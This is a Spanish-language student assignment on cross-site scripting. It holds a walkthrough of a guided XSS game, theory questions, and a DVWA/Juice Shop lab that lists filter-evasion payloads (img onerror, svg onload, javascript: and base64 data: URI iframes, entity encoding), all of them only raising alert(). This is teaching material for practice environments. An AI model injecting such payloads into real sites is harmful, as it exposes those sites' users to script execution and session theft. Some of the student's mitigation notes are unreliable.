## PRÁCTICA 4.3. XSS  (3 puntos)

### PRÁCTICA 4.3.1. XSS prácticos (1 punto)

Desarrolla paso a paso el ejercicio de la práctica donde se muestre claramente que lo estas haciendo tú, y explica qué sucede razonadamente. 
No es solo poner las capturas de pantalla. 
A cada pantalla explica **por qué funciona**, y **cómo podrías evitar** que te hicieran dicho ataque en tu aplicación Web.

---
vamos a empezar con la practica guiada:
Primero nos metemos en la página que nos dan 
vemos como la primera parte es muy sencilla

- <img src="img/image.png">

vemos como al darle al boton  nos sale la alerta

- <img src="img/image copy.png">

--- 

pasamos al segundo nivel y vemos la pista que nos dan

- <img src="img/image copy 2.png">

vemos como si en el imput le ponemos un valor cualquiera y le cerramos las comillas, javascript va a pasar de todo lo que haya y lo va a aceptar por lo que ahi podemos poner nuestro codigo 
- <img src="img/image copy 3.png">

--- 

y nos vamos al stage 3
- <img src="img/image copy 4.png">
vemos la pista que nos da y vemos como si ponemos el codifo al inicio nos dice que no puede encontrar ese sitio en japon, por lo que si inspeccionando elemento podemos cambiar el valor de japon por un script, cuando le demos a search va a llegar a ese codigo y se va a ejecutar:
- <img src="img/image copy 5.png">
- para mitigar este error lo que podemos hacer es sacar los datos de una base de datos, no de manera estatica.

--- 

pasamos al siguiente nivel el 4 y veremos la pista que nos da 
- ![alt text](image-2.png)
vemos como la pista nos dice imput invisible y justo inspeccionando vemos que hay un imput con valor hackme que esta en invisible, tenemos que poner ahi el script pero las comillas no finciona por lo que se pone en ascii  usando &#34 y el codigo (34)
- ![alt text](image-3.png)
vemos que tambien tenemos que cambiarle el tamaño al imput

--- 

Pasamos al stage 5 y vemos lapista qe nos da
- ![alt text](image-4.png)

vemos que el nivel 5 trata sobre longitudes por lo que si inspeccionamos elemento y cambiamos las longitudes, podemos poner el script y lo ejecutará
- ![alt text](image-5.png)
vemos como hemos aceptado
- ![alt text](image-6.png)

--- 

Ahoa pasamos al stage 6
El stage 6 nos habla de que no es necesario usar las etiquetas de script lo cual podemos jugar modificando el value del imput poniendole un evento que se pueda accionar podemos meter el código y cuando le demos a search el imput tendra un value diferente por lo que al darle otra vez al search vacio, se queda ese value y se ejecuta el codigo
- ![alt text](image-7.png)

### PRÁCTICO 4.3.2. XSS teoría (1 punto)

1. ¿Cuál es la diferencia entre XSS almacenado, reflejado y DOM-Based? Explica cada uno con un ejemplo práctico.
2. ¿Qué papel juega el `Content-Type` y el `Content-Security-Policy` (CSP) en la prevención de ataques XSS? ¿Son suficientes por sí solos?
3. Un atacante introduce el siguiente payload en una entrada de comentario:

```html
<script>alert(document.cookie)</script>
```
¿Por qué este vector es tan común, y cómo podría un servidor mal configurado permitirlo?

4. ¿Qué técnicas puede usar un atacante para evadir filtros comunes de XSS, como el filtrado de etiquetas `<script>`? Nombra al menos 3.
5. En una aplicación que filtra etiquetas `<script>`, un atacante logra ejecutar este payload:

```html
<img src=x onerror=alert(1)>
```
¿Por qué funciona este payload si `<script>` está bloqueado? ¿Qué medidas podrían mitigar este bypass?

6. ¿Cuál es la diferencia entre sanitizar y escapar entradas de usuario? ¿Cuándo se debe aplicar cada una?
7. Un campo de búsqueda refleja el `input` del usuario en la página sin escape. ¿Cómo podrías probar si es vulnerable a XSS reflejado? Describe el paso a paso.
8. ¿Por qué los ataques XSS son particularmente peligrosos cuando el usuario atacado es un administrador o tiene permisos elevados? Da un ejemplo de escenario realista.
9. Explica cómo un ataque XSS puede utilizarse para robar tokens de sesión, y por qué los tokens `HttpOnly` ayudan a prevenirlo.
10. ¿Puede un ataque XSS llevar a la ejecución remota de comandos en el servidor (RCE)? Justifica tu respuesta con un análisis técnico.


### PRÁCTICO 4.3.3. XSS avanzado (1 punto)

El objetivo de esta práctica es aprender y ejecutar vectores avanzados de XSS sin usar la etiqueta `<script>`, aplicarlos en distintos contextos, analizar sus efectos y proponer mitigaciones.

**Entorno recomendado:**  
- DVWA (nivel **High** o personalizado)  

#### 1. Preparación del entorno

1. **Arranca DVWA.
2. **Establece el nivel de seguridad en DVWA** en "High" (si no funcionase ve reduciendo el nivel).
3. **Activa Burp Suite** para interceptar y modificar si es necesario.
4. Debes anotar:
   - Payload usado  
   - Lugar de la inyección  
   - Resultado (¿se ejecutó?)  
   - Captura o descripción de efecto  
   - ¿Qué lo hizo funcionar?

### 2. Ejecución de payloads avanzados

#### 1. Inyección en atributo `src` (Reflected XSS)
- URL de prueba: `/vulnerabilities/xss_r/`
- Payload:  
  ```html
  <img src=x onerror=alert('Reflected')>
  ```
- ¿Qué esperar?: Se ejecutará un `alert()` al fallar la carga de imagen.

#### 2. Inyección con `<svg>` (Reflected o Stored)
- Payload:  
  ```html
  <svg/onload=alert('SVG XSS')>
  ```
- Contexto: Funciona bien en campos HTML donde SVG no está filtrado.

#### 3: Eventos en input
- Payload:
  ```html
  <input autofocus onfocus=alert('focus')>
  ```
- Consejo: Inyecta en formularios que se autovisan o en comentarios visibles.

#### 4: `href` con `javascript:`
- Payload:
  ```html
  <a href="javascript:alert('XSS')">haz click</a>
  ```
- ¿Funciona en tu navegador? ¿Está desactivado por CSP?

#### 5. Inyección en `iframe`
- Payload:  
  ```html
  <iframe src="javascript:alert('iframe XSS')">
  ```
- Prueba su ejecución en Juice Shop en el campo de comentarios.

#### 6. XSS usando `data:` URI
- Payload:
  ```html
  <iframe src="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">
  ```
- 📌 Este payload usa Base64 para esconder el script.

#### 7. Encoded entities
- Payload:
  ```html
  <img src=x onerror=&#97;&#108;&#101;&#114;&#116;(1)>
  ```
- 📌 ¿Qué pasa si el filtro solo bloquea “alert” pero no entidades?


### 4. Análisis y reflexión

Responde en tu informe final:

- ¿Cuál fue el payload más efectivo? ¿Por qué?
- ¿Qué técnicas de evasión probaste?
- ¿Qué filtros detectaste activos?
- ¿Cómo evitarías cada tipo de payload como desarrollador?
- ¿Cómo cambiaría el resultado si se aplicara un **CSP restrictivo**?
